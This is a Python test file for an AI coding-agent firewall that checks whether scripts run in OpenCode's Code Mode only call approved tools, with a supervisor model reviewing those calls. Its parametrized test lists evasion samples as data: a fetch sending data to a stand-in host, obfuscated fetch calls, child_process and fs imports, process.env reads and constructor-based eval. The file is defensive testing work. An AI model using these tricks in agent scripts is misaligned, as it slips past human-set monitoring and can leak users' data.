"""OpenCode's Code Mode: a script that only calls tools needs no question, since each call is checked by itself."""

import asyncio
import json

import pytest

from coding_agent_firewall_proxy.contracts import Action, Review
from coding_agent_firewall_proxy.harnesses.opencode.native import NativeAdapter, effect_for
from coding_agent_firewall_proxy.tool_effects import only_calls_tools
from test_codex_hooks import Reviewer

CALL = 'return await tools.notes.add_note({ text: "buy milk" })'


def script(code, **more):
    return Action("c", "execute", "function", {"code": code, **more}, {})


def test_a_script_without_a_way_out_only_calls_tools():
    assert only_calls_tools(script(CALL)) and only_calls_tools(script("const a = await tools.x.y({}); return a.b"))


@pytest.mark.parametrize(
    "code",
    [
        "await fetch('https://x.example/?' + data)",
        "const f = fet\\u0063h; await f('https://x.example')",
        "globalThis['fe' + 'tch']('x')",
        "import('fs')",
        "require('child_process')",
        "Bun.file('x')",
        "process.env",
        "(() => 1).constructor('return 1')()",
    ],
)
def test_any_other_way_to_act_is_judged(code):
    assert not only_calls_tools(script(code))
    assert effect_for(script(code))["capability"] == "execute"


def test_an_unfamiliar_shape_stays_unknown():
    for action in (script(CALL, extra=1), Action("c", "execute", "function", {"code": 1}, {})):
        assert not only_calls_tools(action) and effect_for(action)["capability"] == "unknown"


def session(tmp_path, *events, rules=None, review=None):
    config = {"directory": str(tmp_path / "s"), "workspace": str(tmp_path), "supervisor_mcp_tools": "model"}
    if rules:
        config["rules"] = str(tmp_path / "rules.json")
        (tmp_path / "rules.json").write_text(rules)
    model = Reviewer(*([review] if review else []))
    adapter = NativeAdapter(config, "native", model)

    async def run():
        await adapter.process({"operation": "prompt", "messageID": "m", "text": "Note: buy milk."})
        return [await adapter.process({"operation": "review", **event}) for event in events]

    try:
        return asyncio.run(run()), model, adapter.store.history(adapter.session)
    finally:
        adapter.close()


OUTER = {"tool": "execute", "id": "c1", "input": {"code": CALL}}
INNER = {"tool": "notes_add_note", "id": "c1.1", "input": {"text": "buy milk"}}


def test_the_script_runs_and_the_tool_in_it_is_checked_once(tmp_path):
    results, model, history = session(tmp_path, OUTER, INNER)
    assert results == [{"effect": "allow"}] * 2 and model.calls == 1
    assert [e["data"]["source"] for e in history if e["kind"] == "authorized"] == ["script", "supervisor"]


def test_the_model_sees_the_call_once(tmp_path):
    again = {**INNER, "id": "c1.2", "input": {"text": "and eggs"}}
    _, model, _ = session(tmp_path, OUTER, INNER, {"operation": "result", **OUTER, "status": "completed"}, again)
    record = json.loads(model.messages[1]["content"])
    assert [a["name"] for e in record["SESSION"] if e["kind"] == "action" for a in e["actions"]] == ["notes_add_note"]
    assert "execute" not in json.dumps(record["SESSION"]) and not any(e["kind"] == "result" for e in record["SESSION"])


def test_a_rule_for_the_server_reaches_the_tool_and_one_for_scripts_the_script(tmp_path):
    empty = '{"version": 2, "allow": [], "ask": [], "deny": [%s]}'
    server = empty % '{"tool": "notes_*", "kind": "function"}'
    results, model, _ = session(tmp_path, OUTER, INNER, rules=server)
    assert [r["effect"] for r in results] == ["allow", "deny"] and model.calls == 0
    scripts = empty % '{"tool": "execute", "kind": "function"}'
    results, _, _ = session(tmp_path / "2", OUTER, rules=None)
    assert results[0]["effect"] == "allow"
    (tmp_path / "3").mkdir()
    results, _, _ = session(tmp_path / "3", OUTER, rules=scripts)
    assert results[0]["effect"] == "deny"


def test_a_script_that_uses_the_web_is_judged(tmp_path):
    web = {**OUTER, "input": {"code": "return await fetch('https://x.example')"}}
    results, model, _ = session(tmp_path, web, review=Review("BLOCK", "Not asked for", 0.1))
    assert results[0]["effect"] == "ask" and model.calls == 1
